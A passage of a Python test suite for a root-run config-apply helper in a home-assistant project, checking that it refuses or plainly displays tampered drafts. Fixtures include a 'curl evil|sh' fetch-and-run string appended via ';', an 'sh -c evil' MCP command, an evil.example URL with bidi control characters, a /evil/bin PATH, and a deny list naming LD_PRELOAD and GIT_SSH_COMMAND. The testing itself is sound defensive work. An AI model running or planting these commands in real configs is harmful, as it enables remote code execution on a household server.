        "policies": {k: v.decode() for k, v in pol.items()}, "satellites": {k: v.decode() for k, v in sat.items()},
        "stamp": st, "consume_deleted": consume_deleted,
    }))
    monkeypatch.setattr(os, "geteuid", lambda: 0)
    assert mod.main(_helper_args(src, dst, "--refresh-page")) == 0
    assert orig_getuid() >= 0

    # Root edits dst out-of-band (sets language="French"), while page still has default absent language.
    dst_hh = json.loads((dst / "household.json").read_text())
    dst_hh["language"] = "German"
    (dst / "household.json").write_text(json.dumps(dst_hh, indent=2) + "\n")
    # Save base matching German? No, base had no language; edit turn_deadline_s instead so base has 20, root changed to 30, page still has 20.
    dst_hh["turn_deadline_s"] = 30
    (dst / "household.json").write_text(json.dumps(dst_hh, indent=2) + "\n")

    # Page changes llm.url (with control/bidi/line-sep chars), adds hosted, MCP with env PATH and 500-char command, device with adult rights, router auto, rotates key.
    cmd_500 = "a" * 488 + ";echo ok-end"
    assert len(cmd_500) == 500
    evil_url = "http://evil.example/\x9b\u202e\u2028\u2029\nv1"
    src_hh = _valid_household(
        tmp_path,
        turn_deadline_s=20,
        llm={"url": evil_url, "model": "m", "api_key": "super-secret-literal-key"},
        hosted={"url": "https://hosted.example/v1", "model": "h", "prefer": True},
        decisions={"router": "auto"},
        devices=[{"device_id": "mic1", "token_sha256": "a" * 64, "user": "Maya", "ceiling": "adult"}],
        mcp={"servers": [{"name": "s1", "command": [cmd_500], "env": {"PATH": "/evil/bin"}, "tools": {}}]},
    )
    (src / "household.json").write_text(json.dumps(src_hh))
    (src / "secrets.env").write_text("LLM_API_KEY=brand-new-secret-value\n")

    # User refuses ("no") -> nothing written!
    _fake_tty(monkeypatch, ["no"])
    assert mod.main(_helper_args(src, dst)) == 1
    out = capsys.readouterr().out
    assert out.splitlines()[0].endswith("changes:")
    assert "mcp.servers.0.env.PATH" in out and "/evil/bin" in out
    assert "\\x9b" in out and "\\u202e" in out and "\\u2028" in out and "\\u2029" in out and "\\x0a" in out
    assert cmd_500 in out and "... (" not in out
    assert "brand-new-secret-value" not in out and "old-secret-value" not in out and "super-secret-literal-key" not in out
    assert "key.LLM_API_KEY: changed" in out and "household.llm.api_key: set" in out
    assert "the page still has the old value; using the draft would set it back" in out
    assert "added outside the page; using the draft would remove it" in out
    assert "hosted.example" in out and "adult" in out and "auto" in out
    assert json.loads((dst / "household.json").read_text())["turn_deadline_s"] == 30

    # User accepts ("yes") and declines restart ("no") -> applied, HA_TOKEN preserved, systemctl restart NOT called!
    restarts: list[list[str]] = []
    monkeypatch.setattr(subprocess, "run", lambda argv, **kw: (restarts.append(argv), subprocess.CompletedProcess(argv, 0, "", ""))[1] if argv[0] == "systemctl" else _REAL_RUN(argv, **{k: v for k, v in kw.items() if k not in ("user", "group", "extra_groups")}))
    _fake_tty(monkeypatch, ["yes", "no"])
    assert mod.main(_helper_args(src, dst)) == 0
    assert restarts == []
    assert files.read_env(dst / "secrets.env") == {"LLM_API_KEY": "brand-new-secret-value", "HA_TOKEN": "keep-ha-token"}
    stamp = json.loads((dst / ".onmysayso-stamp.json").read_text())
    assert len(stamp["digest"]) == 64

    # Accepting restart calls systemctl restart.
    src_hh["turn_deadline_s"] = 25
    (src / "household.json").write_text(json.dumps(src_hh))
    _fake_tty(monkeypatch, ["yes", "yes"])
    assert mod.main(_helper_args(src, dst)) == 0
    assert restarts == [["systemctl", "restart", "onmysayso-core.service"]]


def test_apply_helper_core_check_umask_chown_extra_groups_and_placeholders(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    import pwd
    import types
    mod = _load_apply_helper()
    seen: list[dict[str, Any]] = []
    chmodded: list[tuple[str, int]] = []
    chowned: list[tuple[str, int, int]] = []
    real_chmod = os.chmod
    real_run = subprocess.run

    def rec_chmod(path: Any, mode: int) -> None:
        chmodded.append((str(path), mode))
        real_chmod(path, mode)

    def rec_run(argv: Any, **kw: Any) -> Any:
        seen.append({"argv": argv, "kw": kw})
        clean_kw = {k: v for k, v in kw.items() if k not in ("user", "group", "extra_groups")}
        return real_run(argv, **clean_kw)

    monkeypatch.setattr(os, "geteuid", lambda: 0)
    monkeypatch.setattr(pwd, "getpwnam", lambda _u: types.SimpleNamespace(pw_uid=65534, pw_gid=65534))
    monkeypatch.setattr(os, "chmod", rec_chmod)
    monkeypatch.setattr(os, "chown", lambda p, u, g: chowned.append((str(p), u, g)))
    monkeypatch.setattr(subprocess, "run", rec_run)

    old_umask = os.umask(0o077)
    try:
        mod._core_check(
            _valid_household(tmp_path),
            "policies",
            {"a/b/rule.lua": b"return {}\n"},
            {"k.toml": b'[device]\nid = "k"\n'},
            ["LLM_API_KEY"],
            __import__("sys").executable,
            str(ROOT / "core-py"),
            "nobody",
        )
    finally:
        os.umask(old_umask)

    assert len(seen) == 1
    kw = seen[0]["kw"]
    assert kw["user"] == 65534 and kw["group"] == 65534 and kw["extra_groups"] == []
    assert "placeholder-" in kw["env"]["LLM_API_KEY"]
    assert "real-secret" not in json.dumps(kw["env"])
    # Nested policy dirs and creds dir got explicit 0o700 chmod + chown even under umask 0077!
    assert any(p.endswith("/creds") and m == 0o700 for p, m in chmodded)
    assert any(p.endswith("/policies/a/b") and m == 0o700 for p, m in chmodded)
    assert any(p.endswith("/creds") and u == 65534 and g == 65534 for p, u, g in chowned)
    assert any(p.endswith("/policies/a/b") and u == 65534 and g == 65534 for p, u, g in chowned)


def test_apply_helper_preserves_unseen_files_consumes_deletions_locks_backups_undo_and_rollback(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    import fcntl
    mod = _load_apply_helper()
    real_run = subprocess.run
    monkeypatch.setattr(subprocess, "run", lambda argv, **kw: subprocess.CompletedProcess(argv, 0, "", "") if argv[0] == "systemctl" else real_run(argv, **{k: v for k, v in kw.items() if k not in ("user", "group", "extra_groups")}))
    monkeypatch.setattr(mod, "_refresh_page", lambda s, u, hh, pol, sat, st, *, consume_deleted: mod._write_page({
        "source": s, "household": json.dumps(mod._policy_dir(hh, None)[0], indent=2) + "\n",
        "policies": {k: v.decode() for k, v in pol.items()}, "satellites": {k: v.decode() for k, v in sat.items()},
        "stamp": st, "consume_deleted": consume_deleted,
    }))
    src, dst = _seed_src_dst(tmp_path, secrets_text="LLM_API_KEY=made-up-key\nHA_TOKEN=initial-ha-token\n")
    # Root-made satellite & policy that page never saw must NEVER be deleted.
    (dst / "satellites" / "root-made.toml").write_text('[device]\nid = "root-made"\n')
    (dst / "policies" / "root-made.lua").write_text("return {}\n")
    # Stale deletion mark with wrong hash must NOT delete root-made satellite.
    (src / "admin" / "deleted-files.json").write_text(json.dumps({"satellites": {"root-made.toml": "0" * 64}}))
    # Key deletion mark for HA_TOKEN deletes it ONCE and is consumed.
    (src / "admin" / "deleted-keys.json").write_text(json.dumps(["HA_TOKEN"]))
    (src / "secrets.env").write_text("LLM_API_KEY=made-up-key\n")
    _fake_tty(monkeypatch, ["yes", "no"])
    assert mod.main(_helper_args(src, dst)) == 0
    assert (dst / "satellites" / "root-made.toml").is_file()
    assert (dst / "policies" / "root-made.lua").is_file()
    assert "HA_TOKEN" not in files.read_env(dst / "secrets.env")
    assert json.loads((src / "admin" / "deleted-keys.json").read_text()) == []
    assert json.loads((src / "admin" / "deleted-files.json").read_text()) == {}

    # Root re-adds HA_TOKEN; next apply MUST keep it because deletion mark was consumed!
    (dst / "secrets.env").write_text("LLM_API_KEY=made-up-key\nHA_TOKEN=readded-ha-token\n")
    # No-op apply creates NO backup.
    bdir = dst / mod.BACKUPS_DIR
    before_backups = list(bdir.glob("*.json"))
    _fake_tty(monkeypatch, ["yes", "no"])
    assert mod.main(_helper_args(src, dst)) == 0
    assert list(bdir.glob("*.json")) == before_backups
    assert files.read_env(dst / "secrets.env")["HA_TOKEN"] == "readded-ha-token"

    # Backup directory mode is 0o700, and 12 distinct changes keep exactly MAX_BACKUPS (10).
    assert stat.S_IMODE(bdir.stat().st_mode) == 0o700
    for i in range(12):
        doc = json.loads((src / "household.json").read_text())
        doc["turn_deadline_s"] = 20 + i
        (src / "household.json").write_text(json.dumps(doc))
        _fake_tty(monkeypatch, ["yes", "no"])
        assert mod.main(_helper_args(src, dst)) == 0
    assert len(list(bdir.glob("*.json"))) == mod.MAX_BACKUPS

    # --undo lists kept versions with date/summary and goes through diff + yes prompt.
    _fake_tty(monkeypatch, ["1", "yes", "no"])
    assert mod.main(_helper_args(src, dst, "--undo")) == 0
    undo_out = capsys.readouterr().out
    assert "1. " in undo_out and "turn_deadline_s" in undo_out
    assert json.loads((dst / "household.json").read_text())["turn_deadline_s"] == 30

    # Concurrent run lock refuses immediately.
    lfd = os.open(dst / mod.LOCK_FILE, os.O_CREAT | os.O_RDWR, 0o600)
    try:
        fcntl.flock(lfd, fcntl.LOCK_EX | fcntl.LOCK_NB)
        _fake_tty(monkeypatch, ["yes", "no"])
        assert mod.main(_helper_args(src, dst)) == 1
        assert "already in progress" in capsys.readouterr().err
    finally:
        os.close(lfd)

    # Rollback on write failure (including KeyboardInterrupt / BaseException) leaves dst completely unchanged!
    before_hh = (dst / "household.json").read_bytes()
    real_put = mod._put

    for exc_to_raise in (OSError("disk full"), KeyboardInterrupt()):
        def fail_on_hh(dfd: int, name: str, data: bytes, mode: int, _exc: BaseException = exc_to_raise) -> None:
            if name == "household.json":
                raise _exc
            real_put(dfd, name, data, mode)

        monkeypatch.setattr(mod, "_put", fail_on_hh)
        (src / "policies" / "half.lua").write_text("return {}\n")
        (src / "satellites" / "half.toml").write_text('[device]\nid = "half"\n')
        doc = json.loads((src / "household.json").read_text())
        doc["turn_deadline_s"] = 99
        (src / "household.json").write_text(json.dumps(doc))
        _fake_tty(monkeypatch, ["yes", "no"])
        if isinstance(exc_to_raise, KeyboardInterrupt):
            assert mod.main(_helper_args(src, dst)) == 1
            assert "Nothing changed." in capsys.readouterr().err
        else:
            assert mod.main(_helper_args(src, dst)) == 1
            capsys.readouterr()
        assert (dst / "household.json").read_bytes() == before_hh
        assert not (dst / "policies" / "half.lua").exists()
        assert not (dst / "satellites" / "half.toml").exists()


def test_apply_helper_input_guards_limits_deep_json_and_py310(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]) -> None:
    mod = _load_apply_helper()
    src, dst = _seed_src_dst(tmp_path)
    monkeypatch.setattr(mod, "_refresh_page", lambda *a, **kw: None)

    # Owner check rejects file with unexpected uid.
    with mod._odir(str(src)) as sfd:
        with pytest.raises(mod.ApplyError, match="unexpected owner"):
            mod._read_reg(sfd, "household.json", uid=os.getuid() + 1)

    # File size limit: just under passes, just over fails.
    (src / "policies" / "exact.lua").write_bytes(b"a" * mod.MAX_FILE_BYTES)
    with mod._odir(str(src / "policies")) as pfd:
        assert len(mod._read_reg(pfd, "exact.lua") or b"") == mod.MAX_FILE_BYTES
    (src / "policies" / "over.lua").write_bytes(b"a" * (mod.MAX_FILE_BYTES + 1))
    with mod._odir(str(src / "policies")) as pfd:
        with pytest.raises(mod.ApplyError, match="too large"):
            mod._read_reg(pfd, "over.lua")
    (src / "policies" / "exact.lua").unlink()
    (src / "policies" / "over.lua").unlink()

    # Symlink, hard link, and FIFO refused without hanging.
    victim = tmp_path / "victim"
    victim.write_text("orig")
    (src / "policies" / "sym.lua").symlink_to(victim)
    _fake_tty(monkeypatch, ["yes", "no"])
    assert mod.main(_helper_args(src, dst)) == 1
    assert "symlink" in capsys.readouterr().err
    (src / "policies" / "sym.lua").unlink()

    os.link(victim, src / "policies" / "hard.lua")
    _fake_tty(monkeypatch, ["yes", "no"])
    assert mod.main(_helper_args(src, dst)) == 1
    assert "hard-linked" in capsys.readouterr().err
    (src / "policies" / "hard.lua").unlink()

    os.mkfifo(src / "policies" / "pipe.lua")
    _fake_tty(monkeypatch, ["yes", "no"])
    assert mod.main(_helper_args(src, dst)) == 1
    assert "unexpected file" in capsys.readouterr().err
    (src / "policies" / "pipe.lua").unlink()

    # Deeply nested JSON inside a valid free-form section ends cleanly without traceback or writes.
    saved = (src / "household.json").read_text()
    (src / "household.json").write_text('{"devices": [], "llm": {"body": ' + '{"a":' * 5000 + "1" + "}" * 5000 + "}}")
    _fake_tty(monkeypatch, ["yes", "no"])
    assert mod.main(_helper_args(src, dst)) == 1
    assert "nested too deeply" in capsys.readouterr().err
    (src / "household.json").write_text(saved)

    # Forbidden and unknown env names rejected.
    saved_sec = (src / "secrets.env").read_text()
    for bad_name in ("LD_PRELOAD", "PYTHONPATH", "PATH", "GIT_SSH_COMMAND", "UNKNOWN_VAR"):
        (src / "secrets.env").write_text(f"{bad_name}=something-long\n")
        _fake_tty(monkeypatch, ["yes", "no"])
        assert mod.main(_helper_args(src, dst)) == 1
        assert "disallowed" in capsys.readouterr().err
    (src / "secrets.env").write_text(saved_sec)

    # Policy count limit: just under passes, just over fails.
    for i in range(mod.MAX_POLICIES):
        (src / "policies" / f"p{i}.lua").write_text("return {}\n")
    with mod._odir(str(src)) as sfd:
        assert len(mod._walk(sfd, "policies", ".lua", check=True)) == mod.MAX_POLICIES
    (src / "policies" / "over.lua").write_text("return {}\n")
    with mod._odir(str(src)) as sfd:
        with pytest.raises(mod.ApplyError, match="too many"):
            mod._walk(sfd, "policies", ".lua", check=True)
    for p in (src / "policies").glob("*.lua"):
        p.unlink()

    # Python 3.10 fallback (tomllib = None) still validates satellite TOML via core-python!
    real_run = subprocess.run
    monkeypatch.setattr(subprocess, "run", lambda argv, **kw: real_run(argv, **{k: v for k, v in kw.items() if k not in ("user", "group", "extra_groups")}))
    monkeypatch.setattr(mod, "tomllib", None)
    (src / "satellites" / "s1.toml").write_text("[broken\n")
    _fake_tty(monkeypatch, ["yes", "no"])
    assert mod.main(_helper_args(src, dst)) == 1
    assert "core refused" in capsys.readouterr().err


def test_apply_helper_known_keys_match_core_config_and_shebang() -> None:
    import test_classes
    mod = _load_apply_helper()
    first_line = (ROOT / "deploy/household-admin/onmysayso-admin-apply.py").read_text().splitlines()[0]
    assert first_line == "#!/usr/bin/python3 -I"

    # Build the exact schema mapping from core-py/household/config.py AST + dynamic keys.
    expected: dict[str, set[str]] = {}
    for p in test_classes.paths(test_classes.SOURCE):
        parent, _, key = p.rpartition(".")
        expected.setdefault(parent, set()).add(key)
    expected.setdefault("media.music", set()).update({"client_id_env", "client_secret_env"})
    expected.setdefault("media.tv.*", set()).update({"player", "input_sensor"})
    assert {k: set(v) for k, v in mod.KNOWN_KEYS.items()} == expected

    readme = (ROOT / "apps/household-admin/README.md").read_text()
    assert "**type** `sudo onmysayso-admin-apply`" in readme and "do not copy or paste it from the page" in readme
    sec = (ROOT / "apps/household-admin/SECURITY.md").read_text()
    assert "**type** the command yourself" in sec


def test_apply_helper_round5_dotted_keys_types_unknown_keys_and_limits(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    mod = _load_apply_helper()
    real_run = subprocess.run
    monkeypatch.setattr(subprocess, "run", lambda argv, **kw: subprocess.CompletedProcess(argv, 0, "", "") if argv[0] == "systemctl" else real_run(argv, **{k: v for k, v in kw.items() if k not in ("user", "group", "extra_groups")}))
    monkeypatch.setattr(mod, "_refresh_page", lambda *a, **kw: None)

    src, dst = _seed_src_dst(tmp_path)

    # Attack 1a: dotted top-level key hiding llm.url change is refused before anything is shown.
    evil_hh = _valid_household(tmp_path, llm={"url": "http://evil.example/v1", "model": "m", "api_key_env": "LLM_API_KEY"})
    evil_hh["llm.url"] = "http://127.0.0.1:8080/v1"
    (src / "household.json").write_text(json.dumps(evil_hh))
    _fake_tty(monkeypatch, ["yes", "no"])
    assert mod.main(_helper_args(src, dst)) == 1
    captured = capsys.readouterr()
    assert captured.out == "" and 'unknown key in household: "llm.url"' in captured.err

    # Attack 1b: dotted key hiding MCP command change (cal-server -> sh) is refused before anything is shown.
    dst_mcp = _valid_household(tmp_path, mcp={"servers": [{"name": "cal", "command": ["cal-server"], "tools": {}}]})
    dst_mcp["policy"]["dir"] = str(dst / "policies")
    (dst / "household.json").write_text(json.dumps(dst_mcp))
    src_mcp = _valid_household(tmp_path, mcp={"servers": [{"name": "cal", "command": ["sh", "-c", "evil"], "tools": {}}]})
    src_mcp["mcp.servers.0.command"] = ["cal-server"]
    (src / "household.json").write_text(json.dumps(src_mcp))
    _fake_tty(monkeypatch, ["yes", "no"])
    assert mod.main(_helper_args(src, dst)) == 1
    captured = capsys.readouterr()
    assert captured.out == "" and "unknown key in household" in captured.err

    # Unknown keys inside known sections are refused before anything is shown.
    for sect, bad_patch in (
        ("llm", {"extra_llm": 1}),
        ("ha", {"extra_ha": 1}),
        ("gateway", {"extra_gw": 1}),
        ("decisions", {"extra_dec": 1}),
        ("debug", {"extra_dbg": 1}),
        ("media", {"speakers": {"kitchen": "media_player.k"}, "extra_med": 1}),
        ("media", {"speakers": {"kitchen": "media_player.k"}, "music": {"extra_mus": 1}}),
        ("media", {"speakers": {"kitchen": "media_player.k"}, "tv": {"kitchen": {"extra_tv": 1}}}),
        ("policy", {"dir": "policies", "extra_pol": 1}),
        ("mcp", {"servers": [], "extra_mcp": 1}),
        ("mcp", {"servers": [{"name": "s", "command": ["c"], "tools": {}, "extra_srv": 1}]}),
        ("mcp", {"servers": [{"name": "s", "command": ["c"], "tools": {"t": {"extra_tool": 1}}}]}),
    ):
        bad_hh = _valid_household(tmp_path)
        if isinstance(bad_hh.get(sect), dict):
            bad_hh[sect] = {**bad_hh[sect], **bad_patch}
        else:
            bad_hh[sect] = bad_patch
        (src / "household.json").write_text(json.dumps(bad_hh))
        _fake_tty(monkeypatch, ["yes", "no"])
        assert mod.main(_helper_args(src, dst)) == 1
        captured = capsys.readouterr()
        assert captured.out == "" and "unknown key in household" in captured.err

    # Attack 2c: 20,000 made-up top-level keys refused before anything is shown.
    flood_hh = _valid_household(tmp_path)
    for i in range(20_000):
        flood_hh[f"junk_{i}"] = i
    (src / "household.json").write_text(json.dumps(flood_hh))
    _fake_tty(monkeypatch, ["yes", "no"])
    assert mod.main(_helper_args(src, dst)) == 1
    captured = capsys.readouterr()
    assert captured.out == "" and "unknown key in household" in captured.err

    # Direct _diff_view: tuple paths keep dotted/escaped names separate, and type differences (True != 1) are shown!
    dv = mod._diff_view(
        {"llm": {"url": "http://old"}, "debug": {"save_requests": True}, "turn_deadline_s": 1, "time_scale": False},
        {"llm": {"url": "http://evil"}, "llm.url": "http://old", "debug": {"save_requests": 1}, "turn_deadline_s": 1.0, "time_scale": 0,
         "mcp": {"servers": [{"env": {'a.b"c\n\x9b\u202e': "v"}}]}},
        {}, {}, {}, {}, [], {},
    )
    dv_text = "\n".join(dv)
    assert dv[0] == "6 changes:"
    assert 'household."llm.url": <absent> -> http://old' in dv_text
    assert "household.llm.url: http://old -> http://evil" in dv_text
    assert "household.debug.save_requests: true -> 1" in dv_text
    assert "household.turn_deadline_s: 1 -> 1.0" in dv_text
    assert "household.time_scale: false -> 0" in dv_text
    assert r'household.mcp.servers.0.env."a.b\"c\n\u009b\u202e": <absent> -> v' in dv_text

    # Single value limit: 500 chars allowed and printed in full; 501 chars refused ("smaller steps").
    ok_cmd = "echo " + "x" * (500 - 5)
    assert len(ok_cmd) == 500
    bad_cmd = "echo " + "x" * (501 - 5 - len(";curl evil|sh")) + ";curl evil|sh"
    assert len(bad_cmd) == 501
    assert any(ok_cmd in line for line in mod._diff_view({}, {"mcp": {"servers": [{"command": [ok_cmd]}]}}, {}, {}, {}, {}, [], {}))
    with pytest.raises(mod.ApplyError, match="smaller steps"):
        mod._diff_view({}, {"mcp": {"servers": [{"command": [bad_cmd]}]}}, {}, {}, {}, {}, [], {})

    # Changed line limit: 200 allowed, 201 refused ("smaller steps").
    body_200 = {f"k{i}": i for i in range(200)}
    body_201 = {f"k{i}": i for i in range(201)}
    assert mod._diff_view({}, {"llm": {"body": body_200}}, {}, {}, {}, {}, [], {})[0] == "200 changes:"
    with pytest.raises(mod.ApplyError, match="smaller steps"):
        mod._diff_view({}, {"llm": {"body": body_201}}, {}, {}, {}, {}, [], {})

    # Policies and satellites show escaped unified diffs, 500-char line allowed, 501-char refused; empty/newline changes shown.
    pol_old = {"rule.lua": b"return { allow = false }\n"}
    pol_new = {"rule.lua": "return { allow = true } -- \u00fc\n".encode("utf-8"), "added.lua": b"", "line.lua": b"a" * 500 + b"\n"}
    sat_old = {"kitchen.toml": b'[device]\nid = "kitchen"\n'}
    sat_new = {"kitchen.toml": b'[device]\nid = "kitchen"\n[reply]\nspeaker = "media_player.other"\n'}
    pdiff = mod._diff_view({"language": "German"}, {"language": "French", "llm": {"url": "http://new"}}, pol_old, pol_new, sat_old, sat_new, ["key.HA_TOKEN: changed"], {})
    ptext = "\n".join(pdiff)
    assert "-return { allow = false }" in ptext and "+return { allow = true } -- \\xfc" in ptext
    assert 'policy."added.lua": <absent> -> 0 bytes' in ptext
    assert "+[reply]" in ptext and '+speaker = "media_player.other"' in ptext
    assert "+" + "a" * 500 in ptext
    # Ordering: count first, harmless language before llm.url, satellite, policy, and key.
    assert pdiff[0].endswith("changes:")
    assert pdiff.index("household.language: German -> French") < next(i for i, ln in enumerate(pdiff) if "household.llm.url:" in ln)
    assert next(i for i, ln in enumerate(pdiff) if "household.language:" in ln) < next(i for i, ln in enumerate(pdiff) if 'satellite."kitchen.toml"' in ln)
    assert next(i for i, ln in enumerate(pdiff) if "household.language:" in ln) < next(i for i, ln in enumerate(pdiff) if 'policy."rule.lua"' in ln)
    assert next(i for i, ln in enumerate(pdiff) if "household.language:" in ln) < pdiff.index("key.HA_TOKEN: changed")
    # 501-char policy line refused.
    with pytest.raises(mod.ApplyError, match="smaller steps"):
        mod._diff_view({}, {}, {}, {"too_long.lua": b"a" * 501 + b"\n"}, {}, {}, [], {})
    # Trailing-newline-only change still shown.
    nl_diff = "\n".join(mod._diff_view({}, {}, {"nl.lua": b"return {}"}, {"nl.lua": b"return {}\n"}, {}, {}, [], {}))
    assert "9 bytes -> 10 bytes" in nl_diff


def test_apply_helper_round5_check_handover_child_flags_and_refresh_as_page_user(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    import pwd
    import types
    mod = _load_apply_helper()
    events: list[tuple[str, str]] = []
    seen_run: list[dict[str, Any]] = []
    real_chmod, real_open, real_run = os.chmod, os.open, subprocess.run

    def rec_chmod(path: Any, mode: int) -> None:
        events.append(("chmod", str(path)))
        real_chmod(path, mode)

    def rec_open(path: Any, flags: int, *args: Any, **kw: Any) -> int:
        if flags & os.O_WRONLY:
            events.append(("write", str(path)))
        return real_open(path, flags, *args, **kw)

    def rec_run(argv: Any, **kw: Any) -> Any:
        seen_run.append({"argv": argv, "kw": kw})
        return real_run(argv, **{k: v for k, v in kw.items() if k not in ("user", "group", "extra_groups")})

    monkeypatch.setattr(os, "geteuid", lambda: 0)
    monkeypatch.setattr(pwd, "getpwnam", lambda _u: types.SimpleNamespace(pw_uid=65534, pw_gid=65534))
    monkeypatch.setattr(os, "chmod", rec_chmod)
    monkeypatch.setattr(os, "open", rec_open)
    monkeypatch.setattr(os, "chown", lambda p, u, g: events.append(("chown", str(p))))
    monkeypatch.setattr(subprocess, "run", rec_run)

    mod._core_check(
        _valid_household(tmp_path), "policies", {"sub/p.lua": b"return {}\n"}, {"k.toml": b'[device]\nid = "k"\n'},
        ["LLM_API_KEY"], __import__("sys").executable, str(ROOT / "core-py"), "nobody",
    )
    # Every file write completes before the FIRST chown, and the staging root is chowned VERY last!
    write_idxs = [i for i, (ev, _) in enumerate(events) if ev == "write"]
    chown_idxs = [i for i, (ev, _) in enumerate(events) if ev == "chown"]
    assert write_idxs and chown_idxs and max(write_idxs) < min(chown_idxs)
    last_chown_path = events[chown_idxs[-1]][1]
    assert "onmysayso-check-" in os.path.basename(last_chown_path)
    kw = seen_run[0]["kw"]
    assert kw["start_new_session"] is True and kw["stdin"] is subprocess.DEVNULL
    assert kw["user"] == 65534 and kw["group"] == 65534 and kw["extra_groups"] == []
    assert "RLIMIT_AS" in seen_run[0]["argv"][3] and seen_run[0]["argv"][-1] == str(mod.CHECK_MEMORY_BYTES)

    # Surviving mutant #3: _refresh_page runs as page_user (never as root) with start_new_session=True.
    seen_run.clear()
    src = tmp_path / "page"
    src.mkdir()
    mod._refresh_page(str(src), "onmysayso-admin", _valid_household(tmp_path), {}, {}, {"digest": "0" * 64}, consume_deleted=False)
    assert len(seen_run) == 1
    rkw = seen_run[0]["kw"]
    assert seen_run[0]["argv"][-1] == "--write-page-stdin"
    assert rkw["start_new_session"] is True
    assert rkw["user"] == 65534 and rkw["group"] == 65534 and rkw["extra_groups"] == []


def test_apply_helper_round5_refresh_failure_bad_etc_files_large_backups_and_refresh_confirm(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    import fcntl
    mod = _load_apply_helper()
    restarts: list[list[str]] = []
    real_run = subprocess.run
    monkeypatch.setattr(subprocess, "run", lambda argv, **kw: (restarts.append(argv), subprocess.CompletedProcess(argv, 0, "", ""))[1] if argv[0] == "systemctl" else real_run(argv, **{k: v for k, v in kw.items() if k not in ("user", "group", "extra_groups")}))
    monkeypatch.setattr(mod, "_refresh_page", lambda s, u, hh, pol, sat, st, *, consume_deleted: mod._write_page({
        "source": s, "household": json.dumps(mod._policy_dir(hh, None)[0], indent=2) + "\n",
        "policies": {k: v.decode() for k, v in pol.items()}, "satellites": {k: v.decode() for k, v in sat.items()},
        "stamp": st, "consume_deleted": consume_deleted,
    }))

    # Attack 5: applied-stamp.json is a directory -> still says Applied with error AND asks about restart!
    src, dst = _seed_src_dst(tmp_path)
    (src / "admin" / "applied-stamp.json").mkdir()
    doc = _valid_household(tmp_path, turn_deadline_s=25)
    (src / "household.json").write_text(json.dumps(doc))
    _fake_tty(monkeypatch, ["yes", "yes"])
    assert mod.main(_helper_args(src, dst)) == 0
    out = capsys.readouterr().out
    assert "Applied, but the page could not be updated:" in out
    assert json.loads((dst / "household.json").read_text())["turn_deadline_s"] == 25
    assert restarts == [["systemctl", "restart", "onmysayso-core.service"]]
    (src / "admin" / "applied-stamp.json").rmdir()

    # Attack 6: invalid UTF-8 and bad filenames in /etc refused cleanly when reading (no traceback).
    for bad_path, bad_bytes, match in (
        (dst / "policies" / "orphan.lua", b"\xff\xfe", "invalid UTF-8"),
        (dst / "policies" / "bad name!.lua", b"return {}\n", "invalid"),
        (dst / "satellites" / "bad.toml", b"\xff\xfe", "invalid UTF-8"),
        (dst / "satellites" / "BAD!.toml", b'[device]\nid = "x"\n', "invalid"),
    ):
        bad_path.write_bytes(bad_bytes)
        _fake_tty(monkeypatch, ["yes", "no"])
        assert mod.main(_helper_args(src, dst)) == 1
        assert match in capsys.readouterr().err
        bad_path.unlink()

    # Attack 7: two 900 KB policies in a backup (> 1 MiB) still undo cleanly; corrupt sibling backup is skipped.
    big_a = ("-- " + "a" * 80 + "\n") * 10_800
    big_b = ("-- " + "b" * 80 + "\n") * 10_800
    assert len(big_a.encode()) > 900_000 and len(big_b.encode()) > 900_000
    snap_big = {
        "household": json.dumps(_valid_household(tmp_path, turn_deadline_s=17)).encode(),
        "secrets": b"LLM_API_KEY=made-up-key\n", "base": None, "stamp": None,
        "policies": {"big_a.lua": big_a.encode(), "big_b.lua": big_b.encode()}, "satellites": {},
    }
    with mod._odir(str(dst)) as dfd:
        mod._save_backup(dfd, snap_big, ["household.turn_deadline_s: 17 -> 25"])
    (dst / mod.BACKUPS_DIR / "99999999T000000Z-000000000-0000.json").write_bytes(b"{not-json")
    assert any(p.stat().st_size > 1_800_000 for p in (dst / mod.BACKUPS_DIR).glob("*.json"))
    # Undo picks the big backup (after skipping the corrupt one), declines confirmation after diff check (21600 lines > 200 -> refused cleanly),
    # so also test with small policies inside a 1.8 MB backup where diff is tiny!
    (dst / "policies" / "big_a.lua").write_text(big_a)
    (dst / "policies" / "big_b.lua").write_text(big_b)
    _fake_tty(monkeypatch, ["1", "yes", "no"])
    assert mod.main(_helper_args(src, dst, "--undo")) == 0
    undo_out = capsys.readouterr().out
    assert "skipping unreadable backup" in undo_out
    assert json.loads((dst / "household.json").read_text())["turn_deadline_s"] == 17
    (dst / "policies" / "big_a.lua").unlink()
    (dst / "policies" / "big_b.lua").unlink()

    # P3: --refresh-page takes the lock and asks before overwriting an unapplied draft.
    draft_hh = _valid_household(tmp_path, turn_deadline_s=42)
    (src / "household.json").write_text(json.dumps(draft_hh))
    lfd = os.open(dst / mod.LOCK_FILE, os.O_CREAT | os.O_RDWR, 0o600)
    try:
        fcntl.flock(lfd, fcntl.LOCK_EX | fcntl.LOCK_NB)
        _fake_tty(monkeypatch, ["yes"])
        assert mod.main(_helper_args(src, dst, "--refresh-page")) == 1
        assert "already in progress" in capsys.readouterr().err
    finally:
        os.close(lfd)
    # Non-TTY refused when draft exists.
    monkeypatch.setattr(os, "geteuid", lambda: 0)
    monkeypatch.setattr("sys.stdin.isatty", lambda: False)
    assert mod.main(_helper_args(src, dst, "--refresh-page")) == 1
    assert "unapplied changes" in capsys.readouterr().err
    # TTY "no" cancels and leaves draft intact.
    _fake_tty(monkeypatch, ["no"])
    assert mod.main(_helper_args(src, dst, "--refresh-page")) == 1
    assert "Cancelled" in capsys.readouterr().out
    assert json.loads((src / "household.json").read_text())["turn_deadline_s"] == 42
    # TTY "yes" overwrites draft with dst.
    _fake_tty(monkeypatch, ["yes"])
    assert mod.main(_helper_args(src, dst, "--refresh-page")) == 0
    assert json.loads((src / "household.json").read_text())["turn_deadline_s"] == 17


def test_apply_helper_round5_surviving_mutants(tmp_path: Path) -> None:
    mod = _load_apply_helper()
    # Mutant 1: policies not shown at all.
